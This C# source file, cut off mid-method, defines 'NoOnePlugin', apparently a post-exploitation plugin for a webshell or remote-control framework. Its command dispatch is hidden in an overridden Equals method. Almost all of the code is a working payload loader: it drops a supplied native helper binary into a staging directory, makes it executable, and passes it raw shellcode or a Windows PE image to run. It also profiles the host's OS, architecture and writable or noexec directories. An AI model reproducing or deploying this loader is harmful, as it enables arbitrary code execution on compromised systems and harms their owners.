using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;

public sealed class NoOnePlugin
{
    private const int HlpModeProbe = 1;
    private const int HlpModeShellcode = 2;
    private const int HlpModePe = 3;
    private const int MaxCombinedOutputBytes = 160 * 1024;
    private const int MaxInlinePayloadBytes = 256 * 1024;
    private const int MaxFilePayloadBytes = 16 * 1024 * 1024;
    private const int DefaultTimeoutMs = 10000;
    private const int MaxTimeoutMs = 60000;
    private const int MaxHelperSlots = 2;
    private const uint JobObjectExtendedLimitInformation = 9;
    private const uint JobObjectLimitKillOnJobClose = 0x2000u;
    private const uint FileFlagBackupSemantics = 0x02000000u;
    private const uint FileShareAll = 0x00000007u;
    private const uint OpenExisting = 3u;
    private const uint FileAttributeReparsePoint = 0x00000400u;
    private const uint InvalidFileAttributes = 0xFFFFFFFFu;

    private sealed class HelperSlot
    {
        public string BinPath;
        public string DirPath;
        public string Sha256;
    }

    private sealed class OutputBudget
    {
        public readonly object Gate = new object();
        public int Remaining = MaxCombinedOutputBytes;
        public bool Truncated;
    }

    private sealed class StreamDrainer
    {
        private readonly Stream _src;
        private readonly MemoryStream _dst;
        private readonly OutputBudget _budget;

        public StreamDrainer(Stream src, MemoryStream dst, OutputBudget budget)
        {
            _src = src;
            _dst = dst;
            _budget = budget;
        }

        public void Run()
        {
            byte[] buf = new byte[4096];
            try
            {
                int n;
                while ((n = _src.Read(buf, 0, buf.Length)) > 0)
                {
                    lock (_budget.Gate)
                    {
                        int rem = _budget.Remaining;
                        if (rem <= 0)
                        {
                            _budget.Truncated = true;
                        }
                        else if (n > rem)
                        {
                            _dst.Write(buf, 0, rem);
                            _budget.Remaining = 0;
                            _budget.Truncated = true;
                        }
                        else
                        {
                            _dst.Write(buf, 0, n);
                            _budget.Remaining = rem - n;
                        }
                    }
                }
            }
            catch { }
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct JOBOBJECT_BASIC_LIMIT_INFORMATION
    {
        public long PerProcessUserTimeLimit;
        public long PerJobUserTimeLimit;
        public uint LimitFlags;
        public UIntPtr MinimumWorkingSetSize;
        public UIntPtr MaximumWorkingSetSize;
        public uint ActiveProcessLimit;
        public UIntPtr Affinity;
        public uint PriorityClass;
        public uint SchedulingClass;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct IO_COUNTERS
    {
        public ulong ReadOperationCount;
        public ulong WriteOperationCount;
        public ulong OtherOperationCount;
        public ulong ReadTransferCount;
        public ulong WriteTransferCount;
        public ulong OtherTransferCount;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct JOBOBJECT_EXTENDED_LIMIT_INFORMATION
    {
        public JOBOBJECT_BASIC_LIMIT_INFORMATION BasicLimitInformation;
        public IO_COUNTERS IoInfo;
        public UIntPtr ProcessMemoryLimit;
        public UIntPtr JobMemoryLimit;
        public UIntPtr PeakProcessMemoryUsed;
        public UIntPtr PeakJobMemoryUsed;
    }

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr CreateJobObjectW(IntPtr lpJobAttributes, string lpName);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool SetInformationJobObject(IntPtr hJob, uint infoClass, ref JOBOBJECT_EXTENDED_LIMIT_INFORMATION info, int cbInfo);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool AssignProcessToJobObject(IntPtr hJob, IntPtr hProcess);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool TerminateJobObject(IntPtr hJob, uint uExitCode);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr hObject);

#if !NET8_MODERN
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern uint GetFinalPathNameByHandleW(IntPtr hFile, StringBuilder lpszFilePath, uint cchFilePath, uint dwFlags);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern uint GetFileAttributesW(string lpFileName);

    [DllImport("libc", EntryPoint = "realpath", CharSet = CharSet.Ansi)]
    private static extern IntPtr PosixRealPath(string path, IntPtr resolvedPath);

    [DllImport("libc", EntryPoint = "readlink", CharSet = CharSet.Ansi)]
    private static extern IntPtr PosixReadLink(string path, IntPtr buf, IntPtr bufSize);
#endif

    [DllImport("libc", EntryPoint = "chmod", CharSet = CharSet.Ansi)]
    private static extern int PosixChmod(string path, int mode);

    [DllImport("libc", EntryPoint = "kill")]
    private static extern int PosixKill(int pid, int sig);

    private readonly object _sync = new object();
    private readonly List<HelperSlot> _slots = new List<HelperSlot>();
    private volatile object _hostRef;
    private string _stagedHelperPath;
    private string _stagedHelperSha;

    public override int GetHashCode() { return 0x444E4850; }

    public override bool Equals(object obj)
    {
        if (object.ReferenceEquals(this, obj)) return true;
        object[] ctx = obj as object[];
        if (ctx == null || ctx.Length < 1) return false;
        string cmd = ctx[0] as string;
        if (cmd == "host_bind")
        {
            if (ctx.Length >= 2) _hostRef = ctx[1];
            return true;
        }
        if (cmd == "close")
        {
            CleanupHelper();
            return true;
        }
        if (cmd != "exec" || ctx.Length < 3) return false;

        Dictionary<string, object> objArgs = ctx[1] as Dictionary<string, object>;
        Dictionary<string, object> objOut = ctx[2] as Dictionary<string, object>;
        if (objArgs != null && objOut != null)
        {
            RunExec(objArgs, objOut);
            return true;
        }
        Dictionary<string, byte[]> binArgs = ctx[1] as Dictionary<string, byte[]>;
        Dictionary<string, byte[]> binOut = ctx[2] as Dictionary<string, byte[]>;
        if (binArgs != null && binOut != null)
        {
            Dictionary<string, object> tmpArgs = new Dictionary<string, object>();
            foreach (KeyValuePair<string, byte[]> kv in binArgs) tmpArgs[kv.Key] = kv.Value;
            Dictionary<string, object> tmpOut = new Dictionary<string, object>();
            RunExec(tmpArgs, tmpOut);
            foreach (KeyValuePair<string, object> kv in tmpOut)
            {
                if (kv.Value is byte[]) binOut[kv.Key] = (byte[])kv.Value;
                else if (kv.Value != null) binOut[kv.Key] = Encoding.UTF8.GetBytes(Convert.ToString(kv.Value, CultureInfo.InvariantCulture));
            }
            return true;
        }
        return false;
    }

    private void CleanupHelper()
    {
        lock (_sync)
        {
            for (int i = 0; i < _slots.Count; i++)
            {
                DeleteDirectoryRecursive(_slots[i].DirPath);
            }
            _slots.Clear();
            _stagedHelperPath = null;
            _stagedHelperSha = null;
        }
    }

    private bool HasAnyStagedHelper()
    {
        lock (_sync)
        {
            if (!string.IsNullOrEmpty(_stagedHelperPath) && File.Exists(_stagedHelperPath)) return true;
            for (int i = _slots.Count - 1; i >= 0; i--)
            {
                if (File.Exists(_slots[i].BinPath))
                {
                    _stagedHelperPath = _slots[i].BinPath;
                    _stagedHelperSha = _slots[i].Sha256;
                    return true;
                }
            }
            return false;
        }
    }

    private void RunExec(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        Stopwatch sw = Stopwatch.StartNew();
        try
        {
            string action = ArgString(args, "action", "native_status").Trim().ToLowerInvariant();
            if (action == "native_status")
            {
                bool has = HasAnyStagedHelper();
                output["ok"] = "1";
                output["helper_staged"] = has ? "1" : "0";
                output["helper_path"] = has && _stagedHelperPath != null ? _stagedHelperPath : "";
                output["helper_sha256"] = has && _stagedHelperSha != null ? _stagedHelperSha : "";
                return;
            }
            if (action == "native_probe")
            {
                HandleProbe(args, output);
                return;
            }
            if (action == "exec_shellcode")
            {
                HandleExecShellcode(args, output);
                return;
            }
            if (action == "exec_pe")
            {
                HandleExecPe(args, output);
                return;
            }
            if (action == "inspect_pe_file")
            {
                HandleInspectPeFile(args, output);
                return;
            }
            SetErr(output, "invalid_action", "unsupported native helper action: " + action);
        }
        catch (Exception ex)
        {
            SetErr(output, "helper_error", ex.GetType().Name + ": " + ex.Message);
        }
        finally
        {
            if (!output.ContainsKey("duration_ms"))
            {
                output["duration_ms"] = sw.ElapsedMilliseconds.ToString(CultureInfo.InvariantCulture);
            }
        }
    }

    private string ResolveStagingPath(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string allowedRootsRaw = ExtractAllowedRoots(args);
        bool restricted = HasAllowedRoots(allowedRootsRaw);
        string reqStaging = ArgString(args, "staging_dir", "").Trim();
        if (reqStaging.Length == 0) reqStaging = ArgString(args, "staging_path", "").Trim();

        if (restricted)
        {
            if (reqStaging.Length > 0)
            {
                string canon = CanonicalizeWithinAllowedRoots(reqStaging, allowedRootsRaw);
                if (canon == null)
                {
                    SetErr(output, "path_not_allowed", "staging_dir outside allowed_roots: " + reqStaging);
                    return null;
                }
                return canon;
            }
            string selected = SelectAllowedRootStaging(allowedRootsRaw);
            if (selected == null)
            {
                SetErr(output, "path_not_allowed", "no valid staging directory within allowed_roots");
                return null;
            }
            return selected;
        }

        string raw = reqStaging.Length > 0 ? reqStaging : Path.GetTempPath();
        string resolved = CanonicalizePath(raw);
        return resolved ?? raw;
    }

    private string EnsureHelperStaged(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        lock (_sync)
        {
            string allowedRootsRaw = ExtractAllowedRoots(args);
            bool restricted = HasAllowedRoots(allowedRootsRaw);
            string staging = ResolveStagingPath(args, output);
            if (staging == null) return null;

            byte[] helperBytes = ArgBytes(args, "helper_bytes");
            string helperSha = ArgString(args, "helper_sha256", "").Trim().ToLowerInvariant();
            string actualSha = "";
            if (helperBytes != null && helperBytes.Length > 0)
            {
                actualSha = Sha256Hex(helperBytes);
                if (helperSha.Length > 0 && !string.Equals(helperSha, actualSha, StringComparison.OrdinalIgnoreCase))
                {
                    SetErr(output, "digest_mismatch", "native helper sha256 mismatch");
                    return null;
                }
            }

            string lookupSha = actualSha.Length > 0 ? actualSha : (helperSha.Length > 0 ? helperSha : (_stagedHelperSha ?? ""));
            if (lookupSha.Length > 0)
            {
                for (int i = _slots.Count - 1; i >= 0; i--)
                {
                    HelperSlot slot = _slots[i];
                    if (!string.Equals(slot.Sha256, lookupSha, StringComparison.OrdinalIgnoreCase)) continue;
                    if (!File.Exists(slot.BinPath))
                    {
                        _slots.RemoveAt(i);
                        break;
                    }
                    string curBinPath = CanonicalizePath(slot.BinPath);
                    bool okLoc = curBinPath != null && PathWithinRoot(curBinPath, staging);
                    if (okLoc && restricted && CanonicalizeWithinAllowedRoots(curBinPath, allowedRootsRaw) == null)
                    {
                        okLoc = false;
                    }
                    if (okLoc)
                    {
                        _slots.RemoveAt(i);
                        _slots.Add(slot);
                        _stagedHelperPath = slot.BinPath;
                        _stagedHelperSha = lookupSha;
                        return slot.BinPath;
                    }
                    break;
                }
            }

            if (helperBytes == null || helperBytes.Length == 0)
            {
                SetErr(output, "helper_not_available", "helper_bytes required to stage isolated native helper");
                return null;
            }

            if (!Directory.Exists(staging) || !ProbeWritable(staging))
            {
                SetErr(output, "staging_not_writable", "staging directory is not writable: " + staging);
                return null;
            }
            if (IsLinuxNoExec(staging))
            {
                SetErr(output, "staging_noexec", "staging directory is mounted noexec: " + staging);
                return null;
            }

            string hostId = "host";
            object host = _hostRef;
            if (host != null)
            {
                object[] hid = new object[1];
                try { host.Equals(new object[] { "host_id", hid }); } catch { }
                if (hid[0] != null) hostId = Convert.ToString(hid[0], CultureInfo.InvariantCulture);
            }

            string dirPath = Path.Combine(staging, "rt-hlp-" + SanitizeToken(hostId) + "-" + RandomHex(3));
            Directory.CreateDirectory(dirPath);
            string canonDir = CanonicalizePath(dirPath);
            if (canonDir != null) dirPath = canonDir;

            bool isWin = Path.DirectorySeparatorChar == '\\';
            string binPath = Path.Combine(dirPath, isWin ? "dotnet-spawn-helper.exe" : "dotnet-spawn-helper");
            File.WriteAllBytes(binPath, helperBytes);

            if (!isWin && !SetExecutableMode(binPath))
            {
                DeleteDirectoryRecursive(dirPath);
                SetErr(output, "staging_not_writable", "failed to mark helper executable: " + binPath);
                return null;
            }

            if (host != null)
            {
                try { host.Equals(new object[] { "register_temp_dir", new DirectoryInfo(dirPath) }); } catch { }
            }

            for (int i = _slots.Count - 1; i >= 0; i--)
            {
                if (string.Equals(_slots[i].Sha256, actualSha, StringComparison.OrdinalIgnoreCase))
                {
                    DeleteDirectoryRecursive(_slots[i].DirPath);
                    _slots.RemoveAt(i);
                }
            }
            while (_slots.Count >= MaxHelperSlots)
            {
                DeleteDirectoryRecursive(_slots[0].DirPath);
                _slots.RemoveAt(0);
            }
            _slots.Add(new HelperSlot { BinPath = binPath, DirPath = dirPath, Sha256 = actualSha });
            _stagedHelperPath = binPath;
            _stagedHelperSha = actualSha;
            return binPath;
        }
    }

    private void HandleProbe(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string staging = ResolveStagingPath(args, output);
        if (staging == null) return;

        string osName = DetectOsDescription();
        string osArch = DetectProcessArch();
        string normOs = NormalizeOs(osName);
        string normArch = NormalizeArch(osArch);
        string bits = DetectBits(normArch);
        bool writable = Directory.Exists(staging) && ProbeWritable(staging);
        bool noExec = IsLinuxNoExec(staging);
        bool hasStaged = HasAnyStagedHelper();

        output["ok"] = "1";
        output["os_name"] = osName;
        output["os_arch"] = osArch;
        output["target_os"] = normOs;
        output["target_arch"] = normArch;
        output["target_bits"] = bits;
        output["staging_dir"] = staging;
        output["staging_writable"] = writable ? "1" : "0";
        output["staging_noexec"] = noExec ? "1" : "0";
        output["helper_staged"] = hasStaged ? "1" : "0";

        if (IsTrue(ArgString(args, "verify_helper", "0")) || ArgBytes(args, "helper_bytes") != null)
        {
            string binPath = EnsureHelperStaged(args, output);
            if (binPath == null) return;
            RunHelperFrame(binPath, HlpModeProbe, 0, 0, new byte[0], new byte[0], 5000, output);
            output["helper_path"] = binPath;
            output["helper_sha256"] = _stagedHelperSha ?? "";
            output["helper_staged"] = "1";
        }
    }

    private void HandleExecShellcode(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string targetOs = NormalizeOs(DetectOsDescription());
        string targetArch = NormalizeArch(DetectProcessArch());
        string targetBits = DetectBits(targetArch);
        string declOs = NormalizeOs(ArgString(args, "declared_os", ""));
        string declArch = NormalizeArch(ArgString(args, "declared_arch", ""));
        string declBits = ArgString(args, "declared_bits", "").Trim();

        if (declOs.Length == 0 || declArch.Length == 0 || declBits.Length == 0)
        {
            SetErr(output, "platform_mismatch", "declared_os, declared_arch, and declared_bits are required");
            return;
        }
        if (targetOs != declOs || targetArch != declArch || targetBits != declBits)
        {
            SetErr(output, "platform_mismatch",
                "declared triple " + declOs + "/" + declArch + "/" + declBits +
                " does not match target " + targetOs + "/" + targetArch + "/" + targetBits);
            return;
        }

        byte[] payload = ResolvePayload(args, output, MaxInlinePayloadBytes);
        if (payload == null) return;
        string binPath = EnsureHelperStaged(args, output);
        if (binPath == null) return;
        int entryOffset = ParseInt(ArgString(args, "entry_offset", "0"), 0);
        byte[] argBytes = ArgBytes(args, "arg_bytes") ?? Encoding.UTF8.GetBytes(ArgString(args, "arg_text", ""));
        int timeoutMs = ParseTimeoutMs(ArgString(args, "timeout_ms", ""));
        RunHelperFrame(binPath, HlpModeShellcode, 0, entryOffset, payload, argBytes, timeoutMs, output);
        output["execution_mode"] = "helper";
        output["payload_bytes"] = payload.Length.ToString(CultureInfo.InvariantCulture);
    }

    private void HandleInspectPeFile(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string path = ArgString(args, "payload_path", "").Trim();
        if (path.Length == 0) path = ArgString(args, "path", "").Trim();
        if (path.Length == 0 || HasControlChar(path))
        {
            SetErr(output, "invalid_argument", "valid payload_path is required");
            return;
        }

        string allowedRootsRaw = ExtractAllowedRoots(args);
        if (HasAllowedRoots(allowedRootsRaw))
        {
            string canon = CanonicalizeWithinAllowedRoots(path, allowedRootsRaw);
            if (canon == null)
            {
                SetErr(output, "path_not_allowed", "PE payload path outside allowed_roots: " + path);
                return;
            }
            path = canon;
        }
        else
        {
            string canon = CanonicalizePath(path);
            if (canon != null) path = canon;
        }

        if (!File.Exists(path))
        {
            SetErr(output, "not_found", "payload file not found: " + path);
            return;
        }

        FileInfo fi = new FileInfo(path);
        long fileLen = fi.Length;
        if (fileLen <= 0L || fileLen > (long)MaxFilePayloadBytes)
        {
            SetErr(output, "payload_too_large", "payload file size " + fileLen + " exceeds 16 MiB limit");
            return;
        }

        byte[] hdr = new byte[(int)Math.Min(fileLen, 4096L)];
        int hdrRead = 0;
        using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
        {
            while (hdrRead < hdr.Length)
            {
                int n = fs.Read(hdr, hdrRead, hdr.Length - hdrRead);
                if (n <= 0) break;
                hdrRead += n;
            }
        }
        if (hdrRead < 64 || hdr[0] != (byte)'M' || hdr[1] != (byte)'Z')
        {
            SetErr(output, "invalid_payload", "missing MZ header in PE image");
            return;
        }
        long peOff = ((long)(hdr[60] & 0xFF))
            | ((long)(hdr[61] & 0xFF) << 8)
            | ((long)(hdr[62] & 0xFF) << 16)
            | ((long)(hdr[63] & 0xFF) << 24);
        if (peOff <= 0L || peOff + 6L > fileLen)
        {
            SetErr(output, "invalid_payload", "invalid e_lfanew offset in PE image");
            return;
        }

        byte[] sig = new byte[6];
        if (peOff + 6L <= (long)hdrRead)
        {
            Buffer.BlockCopy(hdr, (int)peOff, sig, 0, 6);
        }
        else
        {
            using (FileStream fs2 = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            {
                fs2.Seek(peOff, SeekOrigin.Begin);
                int got = 0;
                while (got < 6)
                {
                    int n = fs2.Read(sig, got, 6 - got);
                    if (n <= 0) break;
                    got += n;
                }
                if (got < 6)
                {
                    SetErr(output, "invalid_payload", "truncated PE signature");
                    return;
                }
            }
        }

        if (sig[0] != (byte)'P' || sig[1] != (byte)'E' || sig[2] != 0 || sig[3] != 0)
        {
            SetErr(output, "invalid_payload", "missing PE signature");
            return;
        }
        int machine = (sig[4] & 0xFF) | ((sig[5] & 0xFF) << 8);
        if (machine == 0x8664)
        {
            output["ok"] = "1";
            output["pe_arch"] = "x86_64";
            return;
        }
        if (machine == 0x014c)
        {
            output["ok"] = "1";
            output["pe_arch"] = "x86";
            return;
        }
        SetErr(output, "unsupported_platform", "unsupported PE machine 0x" + machine.ToString("x", CultureInfo.InvariantCulture));
    }

    private void HandleExecPe(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string targetOs = NormalizeOs(DetectOsDescription());
        if (targetOs != "windows")
        {
            SetErr(output, "unsupported_platform", "Windows PE execution requires a Windows target runtime (detected: " + targetOs + ")");
            return;
        }

        byte[] payload = ResolvePayload(args, output, MaxFilePayloadBytes);
        if (payload == null) return;
        string binPath = EnsureHelperStaged(args, output);
        if (binPath == null) return;
        string exportName = ArgString(args, "export_name", "").Trim();
        string argText = ArgString(args, "arg_text", "");
        byte[] argBytes = exportName.Length > 0 ? Encoding.UTF8.GetBytes(exportName) : new byte[0];
        int flags = exportName.Length > 0 ? 2 : 0;
        int timeoutMs = ParseTimeoutMs(ArgString(args, "timeout_ms", ""));
        RunHelperFrame(binPath, HlpModePe, flags, 0, payload, argBytes, timeoutMs, output);
        output["execution_mode"] = "helper";
        output["payload_bytes"] = payload.Length.ToString(CultureInfo.InvariantCulture);
        if (argText.Length > 0)
        {
            output["arg_text_supported"] = "0";
            output["arg_text_note"] = "Helper v1 PE mode only carries export_name in the arg frame; PE command-line arg_text is not forwarded to the PE entrypoint";
        }
    }

    private byte[] ResolvePayload(Dictionary<string, object> args, Dictionary<string, object> output, int maxInlineBytes)
    {
        byte[] inline = ArgBytes(args, "payload");
        if (inline != null)
        {
            if (inline.Length == 0 || inline.Length > maxInlineBytes)
            {
                SetErr(output, "payload_too_large", "payload size out of bounds (1.." + maxInlineBytes + ")");
                return null;
            }
            return inline;
        }

        string path = ArgString(args, "payload_path", "").Trim();
        if (path.Length > 0)
        {
            if (HasControlChar(path))
            {
                SetErr(output, "invalid_argument", "invalid character in payload_path");
                return null;
            }
            string allowedRootsRaw = ExtractAllowedRoots(args);
            if (HasAllowedRoots(allowedRootsRaw))
            {
                string canon = CanonicalizeWithinAllowedRoots(path, allowedRootsRaw);
                if (canon == null)
                {
                    SetErr(output, "path_not_allowed", "payload_path outside allowed_roots: " + path);
                    return null;
                }
                path = canon;
            }
            else
            {
                string canon = CanonicalizePath(path);
                if (canon != null) path = canon;
            }

            if (!File.Exists(path))
            {
                SetErr(output, "not_found", "payload file not found: " + path);
                return null;
            }
            long len = new FileInfo(path).Length;
            if (len <= 0L || len > (long)MaxFilePayloadBytes)
            {
                SetErr(output, "payload_too_large", "payload file size " + len + " exceeds 16 MiB limit");
                return null;
            }
            return File.ReadAllBytes(path);
        }

        SetErr(output, "invalid_argument", "payload bytes or payload_path required");
        return null;
    }

    private static void RunHelperFrame(
        string binPath,
        int mode,
        int flags,
        int entryOffset,
        byte[] payload,
        byte[] argBytes,
        int timeoutMs,
        Dictionary<string, object> output)
    {
        bool isWin = Path.DirectorySeparatorChar == '\\';
        IntPtr jobHandle = IntPtr.Zero;
        Process proc = null;

        try
        {
            if (isWin) jobHandle = CreateKillOnCloseJob();

            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = binPath;
            psi.UseShellExecute = false;
            psi.RedirectStandardInput = true;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.CreateNoWindow = true;

            proc = new Process();
            proc.StartInfo = psi;
            if (!proc.Start())
            {
                SetErr(output, "helper_error", "failed to start isolated helper");
                return;
            }

            if (isWin && jobHandle != IntPtr.Zero)
            {
                try { AssignProcessToJobObject(jobHandle, proc.Handle); } catch { }
            }

            MemoryStream stdoutBuf = new MemoryStream();
            MemoryStream stderrBuf = new MemoryStream();
            OutputBudget budget = new OutputBudget();

            Thread tOut = new Thread(new StreamDrainer(proc.StandardOutput.BaseStream, stdoutBuf, budget).Run);
            Thread tErr = new Thread(new StreamDrainer(proc.StandardError.BaseStream, stderrBuf, budget).Run);
            tOut.IsBackground = true;
            tErr.IsBackground = true;
            tOut.Start();
            tErr.Start();

            try
            {
                byte[] hdr = new byte[20];
                hdr[0] = (byte)'R';
                hdr[1] = (byte)'T';
                hdr[2] = (byte)'H';
                hdr[3] = (byte)'P';
                hdr[4] = 1;
                hdr[5] = (byte)mode;
                WriteBE16(hdr, 6, flags);
                WriteBE32(hdr, 8, entryOffset);
                WriteBE32(hdr, 12, payload.Length);
                WriteBE32(hdr, 16, argBytes.Length);

                Stream stdin = proc.StandardInput.BaseStream;
                stdin.Write(hdr, 0, hdr.Length);
                if (payload.Length > 0) stdin.Write(payload, 0, payload.Length);
                if (argBytes.Length > 0) stdin.Write(argBytes, 0, argBytes.Length);
                stdin.Flush();
            }
            catch { }
            finally
            {
                try { proc.StandardInput.Close(); } catch { }
            }

            bool exited = proc.WaitForExit(timeoutMs);
            bool timedOut = !exited;
            int exitCode = -1;
            if (timedOut)
            {
                KillProcessTree(proc, jobHandle, isWin);
                try { proc.WaitForExit(500); } catch { }
                CompleteDrains(proc, tOut, tErr, 300, 500);
            }
            else
            {
                proc.WaitForExit();
                exitCode = proc.ExitCode;
                CompleteDrains(proc, tOut, tErr, 1000, 500);
            }

            string stdoutStr = Encoding.UTF8.GetString(stdoutBuf.ToArray());
            string stderrStr = Encoding.UTF8.GetString(stderrBuf.ToArray());
            bool isProtocolExit = (exitCode >= 64 && exitCode <= 68);
            bool crashed;
            if (timedOut || isProtocolExit)
            {
                crashed = false;
            }
            else if (isWin)
            {
                crashed = (exitCode < 0);
            }
            else
            {
                crashed = (exitCode < 0 || exitCode >= 128);
            }

            output["exit_code"] = exitCode.ToString(CultureInfo.InvariantCulture);
            output["stdout"] = stdoutStr;
            output["stderr"] = stderrStr;
            output["truncated"] = budget.Truncated ? "1" : "0";
            output["timed_out"] = timedOut ? "1" : "0";
            output["crashed"] = crashed ? "1" : "0";
            output["output_bytes"] = (stdoutBuf.Length + stderrBuf.Length).ToString(CultureInfo.InvariantCulture);

            if (timedOut)
            {
                SetErr(output, "execution_timeout", "isolated helper timed out after " + timeoutMs + " ms and was terminated");
                return;
            }

            string[] parsedErr = ScanHelperErrorLine(stderrStr);
            if (parsedErr != null)
            {
                SetErr(output, parsedErr[0], parsedErr[1]);
                return;
            }
            if (isProtocolExit)
            {
                string mapped = MapProtocolExitCode(exitCode);
                string msg = stderrStr.Trim().Length > 0 ? stderrStr.Trim() : ("helper exited with protocol error code " + exitCode);
                SetErr(output, mapped, msg);
                return;
            }
            output["ok"] = "1";
        }
        finally
        {
            if (jobHandle != IntPtr.Zero)
            {
                try { CloseHandle(jobHandle); } catch { }
            }
            if (proc != null)
            {
                try { proc.Dispose(); } catch { }
            }
        }
    }

    private static IntPtr CreateKillOnCloseJob()
    {
        try
        {
            IntPtr job = CreateJobObjectW(IntPtr.Zero, null);
            if (job == IntPtr.Zero) return IntPtr.Zero;
            JOBOBJECT_EXTENDED_LIMIT_INFORMATION info = new JOBOBJECT_EXTENDED_LIMIT_INFORMATION();
            info.BasicLimitInformation.LimitFlags = JobObjectLimitKillOnJobClose;
            int sz = Marshal.SizeOf(typeof(JOBOBJECT_EXTENDED_LIMIT_INFORMATION));
            if (!SetInformationJobObject(job, JobObjectExtendedLimitInformation, ref info, sz))
            {
                CloseHandle(job);
                return IntPtr.Zero;
            }
            return job;
        }
        catch
        {
            return IntPtr.Zero;
        }
    }

    private static void KillProcessTree(Process proc, IntPtr jobHandle, bool isWin)
    {
        if (proc == null) return;
        if (isWin && jobHandle != IntPtr.Zero)
        {
            try { TerminateJobObject(jobHandle, 1u); } catch { }
        }
        if (!isWin)
        {
            int pid = -1;
            try { pid = proc.Id; } catch { }
            if (pid > 1)
            {
                KillLinuxDescendants(pid);
                try { PosixKill(-pid, 9); } catch { }
            }
        }
#if NET8_MODERN
        try { proc.Kill(true); } catch { }
#else
        try { proc.Kill(); } catch { }
#endif
        try { proc.StandardInput.Close(); } catch { }
        try { proc.StandardOutput.Close(); } catch { }
        try { proc.StandardError.Close(); } catch { }
    }

    private static void KillLinuxDescendants(int rootPid)
    {
        try
        {
            if (!Directory.Exists("/proc")) return;
            Dictionary<int, List<int>> children = new Dictionary<int, List<int>>();
            string[] dirs = Directory.GetDirectories("/proc");
            for (int i = 0; i < dirs.Length; i++)
            {
                string name = Path.GetFileName(dirs[i]);
                int pid;
                if (!int.TryParse(name, out pid) || pid <= 1) continue;
                int ppid = ReadLinuxPpid(dirs[i]);
                if (ppid <= 0) continue;
                List<int> list;
                if (!children.TryGetValue(ppid, out list))
                {
                    list = new List<int>();
                    children[ppid] = list;
                }
                list.Add(pid);
            }

            List<int> descendants = new List<int>();
            Queue<int> queue = new Queue<int>();
            queue.Enqueue(rootPid);
            while (queue.Count > 0)
            {
                int cur = queue.Dequeue();
                List<int> kids;
                if (!children.TryGetValue(cur, out kids)) continue;
                for (int i = 0; i < kids.Count; i++)
                {
                    int child = kids[i];
                    descendants.Add(child);
                    queue.Enqueue(child);
                }
            }
            for (int i = descendants.Count - 1; i >= 0; i--)
            {
                try { PosixKill(descendants[i], 9); } catch { }
            }
        }
        catch { }
    }

    private static int ReadLinuxPpid(string procDir)
    {
        try
        {
            string stat = File.ReadAllText(Path.Combine(procDir, "stat"));
            int closeParen = stat.LastIndexOf(')');
            if (closeParen < 0 || closeParen + 2 >= stat.Length) return -1;
            string rest = stat.Substring(closeParen + 2);
            string[] parts = rest.Split(new char[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
            if (parts.Length < 2) return -1;
            int ppid;
            return int.TryParse(parts[1], out ppid) ? ppid : -1;
        }
        catch
        {
            return -1;
        }
    }

    private static void CompleteDrains(Process proc, Thread tOut, Thread tErr, int waitBeforeCloseMs, int waitAfterCloseMs)
    {
        if (WaitForDrains(tOut, tErr, waitBeforeCloseMs)) return;
        try { proc.StandardOutput.Close(); } catch { }
        try { proc.StandardError.Close(); } catch { }
        WaitForDrains(tOut, tErr, waitAfterCloseMs);
    }

    private static bool WaitForDrains(Thread tOut, Thread tErr, int timeoutMs)
    {
        Stopwatch sw = Stopwatch.StartNew();
        while (sw.ElapsedMilliseconds < timeoutMs)
        {
            if (!tOut.IsAlive && !tErr.IsAlive) return true;
            Thread.Sleep(20);
        }
        return !tOut.IsAlive && !tErr.IsAlive;
    }

    private static string[] ScanHelperErrorLine(string stderrStr)
    {
        if (string.IsNullOrEmpty(stderrStr) || stderrStr.IndexOf("HLP_ERR:", StringComparison.Ordinal) < 0) return null;
        string[] lines = stderrStr.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
        for (int i = 0; i < lines.Length; i++)
        {
            string ln = lines[i].Trim();
            int pos = ln.IndexOf("HLP_ERR:", StringComparison.Ordinal);
            if (pos < 0) continue;
            string rest = ln.Substring(pos + 8);
            int c1 = rest.IndexOf(':');
            if (c1 > 0)
            {
                string ec = rest.Substring(0, c1).Trim();
                string em = rest.Substring(c1 + 1).Trim();
                if (ec.Length > 0) return new string[] { ec, em.Length > 0 ? em : ec };
            }
            else if (rest.Trim().Length > 0)
            {
                string ec = rest.Trim();
                return new string[] { ec, ec };
            }
        }
        return null;
    }

    private static string MapProtocolExitCode(int exitCode)
    {
        if (exitCode == 64) return "unsupported_platform";
        if (exitCode == 65) return "bad_frame";
        if (exitCode == 66) return "invalid_payload";
        if (exitCode == 67) return "mem_protect";
        if (exitCode == 68) return "pe_import_failed";
        return "helper_error";
    }

    // ==================== Canonical Path & Allowed Roots ====================

    private static string SelectAllowedRootStaging(string allowedRootsRaw)
    {
